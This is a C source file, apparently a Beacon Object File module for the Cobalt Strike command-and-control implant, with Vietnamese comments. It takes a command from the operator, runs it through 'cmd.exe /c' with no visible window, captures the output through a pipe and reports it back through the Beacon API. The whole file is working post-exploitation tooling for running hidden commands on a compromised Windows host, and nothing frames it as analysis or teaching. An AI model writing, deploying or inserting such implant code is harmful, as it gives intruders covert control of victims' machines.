#include <stdint.h>
#include <stddef.h>

#ifdef _WIN64
#define WINAPI
#else
#define WINAPI __stdcall
#endif

typedef void*    HANDLE;
typedef int      BOOL;
typedef uint32_t DWORD;
typedef uint16_t WORD;
typedef unsigned char BYTE;

#define FALSE 0
#define TRUE  1
#define INFINITE 0xFFFFFFFF
#define STARTF_USESHOWWINDOW 0x00000001
#define STARTF_USESTDHANDLES 0x00000100
#define CREATE_NO_WINDOW     0x08000000
#define GENERIC_READ         0x80000000
#define FILE_SHARE_READ      0x00000001
#define FILE_SHARE_WRITE     0x00000002
#define OPEN_EXISTING        3
#define FILE_ATTRIBUTE_NORMAL 0x80
#define HANDLE_FLAG_INHERIT  0x00000001

typedef struct {
    DWORD nLength;
    void* lpSecurityDescriptor;
    BOOL  bInheritHandle;
} SECURITY_ATTRIBUTES;

typedef struct {
    DWORD  cb;
    char*  lpReserved;
    char*  lpDesktop;
    char*  lpTitle;
    DWORD  dwX;
    DWORD  dwY;
    DWORD  dwXSize;
    DWORD  dwYSize;
    DWORD  dwXCountChars;
    DWORD  dwYCountChars;
    DWORD  dwFillAttribute;
    DWORD  dwFlags;
    WORD   wShowWindow;
    WORD   cbReserved2;
    BYTE*  lpReserved2;
    HANDLE hStdInput;
    HANDLE hStdOutput;
    HANDLE hStdError;
} STARTUPINFOA;

typedef struct {
    HANDLE hProcess;
    HANDLE hThread;
    DWORD  dwProcessId;
    DWORD  dwThreadId;
} PROCESS_INFORMATION;

/* Win32 API: __stdcall trên x86, mặc định trên x64 */
__declspec(dllimport) BOOL   WINAPI KERNEL32$CreatePipe(HANDLE* hReadPipe, HANDLE* hWritePipe, SECURITY_ATTRIBUTES* sa, DWORD nSize);
__declspec(dllimport) HANDLE WINAPI KERNEL32$CreateFileA(const char* name, DWORD access, DWORD share, SECURITY_ATTRIBUTES* sa, DWORD disp, DWORD flags, HANDLE tmpl);
__declspec(dllimport) BOOL   WINAPI KERNEL32$CreateProcessA(const char* app, char* cmdline, void* pa, void* ta, BOOL inherit, DWORD flags, void* env, const char* cwd, STARTUPINFOA* si, PROCESS_INFORMATION* pi);
__declspec(dllimport) BOOL   WINAPI KERNEL32$ReadFile(HANDLE h, void* buf, DWORD n, DWORD* got, void* ov);
__declspec(dllimport) DWORD  WINAPI KERNEL32$WaitForSingleObject(HANDLE h, DWORD ms);
__declspec(dllimport) BOOL   WINAPI KERNEL32$GetExitCodeProcess(HANDLE h, DWORD* code);
__declspec(dllimport) BOOL   WINAPI KERNEL32$CloseHandle(HANDLE h);
__declspec(dllimport) BOOL   WINAPI KERNEL32$SetHandleInformation(HANDLE h, DWORD mask, DWORD flags);
__declspec(dllimport) DWORD  WINAPI KERNEL32$GetLastError(void);

/* Beacon API: __cdecl (KHÔNG dùng WINAPI) */
typedef struct { char *original; char *buffer; int length; int size; } datap;

__declspec(dllimport) void  BeaconDataParse(datap *p, char *b, int s);
__declspec(dllimport) char* BeaconDataExtract(datap *p, int *sz);
__declspec(dllimport) void  BeaconPrintf(int type, const char *fmt, ...);

static void zero_mem(void *p, size_t n) {
    unsigned char *b = (unsigned char*)p;
    for (size_t i = 0; i < n; i++) b[i] = 0;
}

void go(char *args, int length) {
    datap parser;
    BeaconDataParse(&parser, args, length);

    int cmd_len;
    char *cmd = BeaconDataExtract(&parser, &cmd_len);

    BeaconPrintf(0, "[dbg] cmd=%s cmd_len=%d\n",
                 cmd, cmd_len);

    if (!cmd || cmd_len <= 1) {
        BeaconPrintf(0, "[-] usage: cmd.o <command>\n");
        return;
    }

    /* build "cmd.exe /c <cmd>" */
    char cmdline[1024];
    const char *prefix = "cmd.exe /c ";
    int i = 0;
    while (prefix[i] && i < (int)sizeof(cmdline) - 1) { cmdline[i] = prefix[i]; i++; }
    int j = 0;
    while (cmd[j] && i < (int)sizeof(cmdline) - 1) { cmdline[i++] = cmd[j++]; }
    cmdline[i] = 0;

    BeaconPrintf(0, "[*] %s\n", cmdline);

    SECURITY_ATTRIBUTES sa;
    sa.nLength = sizeof(sa);
    sa.lpSecurityDescriptor = NULL;
    sa.bInheritHandle = TRUE;

    HANDLE hRead = NULL, hWrite = NULL;
    if (!KERNEL32$CreatePipe(&hRead, &hWrite, &sa, 0)) {
        BeaconPrintf(0, "[-] CreatePipe failed: err=%u\n", (unsigned)KERNEL32$GetLastError());
        return;
    }
    KERNEL32$SetHandleInformation(hRead, HANDLE_FLAG_INHERIT, 0);

    HANDLE hNul = KERNEL32$CreateFileA("NUL", GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                              &sa, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);

    STARTUPINFOA    si;
    PROCESS_INFORMATION pi;
    zero_mem(&si, sizeof(si));
    zero_mem(&pi, sizeof(pi));
    si.cb         = sizeof(si);
    si.dwFlags    = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = 0;
    si.hStdInput  = hNul;
    si.hStdOutput = hWrite;
    si.hStdError  = hWrite;

    BOOL ok = KERNEL32$CreateProcessA(
        NULL, cmdline, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi
    );

    KERNEL32$CloseHandle(hWrite);
    if (hNul) KERNEL32$CloseHandle(hNul);

    if (!ok) {
        BeaconPrintf(0, "[-] CreateProcessA failed: err=%u\n", (unsigned)KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hRead);
        return;
    }

    BeaconPrintf(0, "[+] pid=%u\n", (unsigned)pi.dwProcessId);

    char  buf[1024];
    DWORD nread = 0;
    for (;;) {
        nread = 0;
        if (!KERNEL32$ReadFile(hRead, buf, sizeof(buf) - 1, &nread, NULL)) break;
        if (nread == 0) break;
        buf[nread] = 0;
        BeaconPrintf(0, "%s", buf);
    }
    KERNEL32$CloseHandle(hRead);

    KERNEL32$WaitForSingleObject(pi.hProcess, INFINITE);
    DWORD exit_code = 0;
    KERNEL32$GetExitCodeProcess(pi.hProcess, &exit_code);

    KERNEL32$CloseHandle(pi.hThread);
    KERNEL32$CloseHandle(pi.hProcess);
}